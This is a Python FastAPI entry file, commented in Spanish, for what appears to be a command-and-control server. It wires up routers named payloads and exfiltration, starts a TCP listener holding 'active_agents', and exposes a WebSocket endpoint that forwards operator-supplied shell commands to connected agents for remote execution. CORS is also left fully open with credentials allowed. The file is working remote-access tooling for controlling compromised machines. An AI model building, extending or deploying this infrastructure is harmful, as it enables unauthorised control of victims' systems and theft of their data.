import asyncio
import json
from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.middleware.cors import CORSMiddleware
from app.core.config import settings
from app.listeners.tcp_listener import start_tcp_listener, active_agents
from app.listeners.ws_manager import ws_manager
from app.api import auth, payloads, exfiltration

app = FastAPI(title=settings.PROJECT_NAME)

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# Incluir las rutas tradicionales de la API
app.include_router(auth.router, prefix=settings.API_V1_STR)
app.include_router(payloads.router, prefix=settings.API_V1_STR)
app.include_router(exfiltration.router, prefix=settings.API_V1_STR)

@app.on_event("startup")
async def startup_event():
    # Levantar el listener de sockets TCP en el loop asíncrono principal
    asyncio.create_task(start_tcp_listener())

@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket):
    await ws_manager.connect(websocket)
    try:
        while True:
            data = await websocket.receive_json()
            
            # --- AGREGA ESTO ---
            if data.get("action") == "subscribe":
                agent_id = data.get("agent_id")
                # Aquí asociamos el websocket actual con el agente solicitado
                ws_manager.subscribe_to_agent(websocket, agent_id)
                print(f"[*] Cliente suscrito a: {agent_id}")
            # -------------------

            elif data.get("action") == "execute":
                target = data.get("target")
                cmd = data.get("command")
                
                if target in active_agents:
                    writer = active_agents[target]["writer"]
                    payload = {"action": "execute", "command": cmd}
                    writer.write((json.dumps(payload) + "\n").encode('utf-8'))
                    await writer.drain()
                else:
                    await websocket.send_json({"type": "command_result", "agent_id": target, "output": "Error: Nodo fuera de línea."})
    except WebSocketDisconnect:
        ws_manager.disconnect(websocket)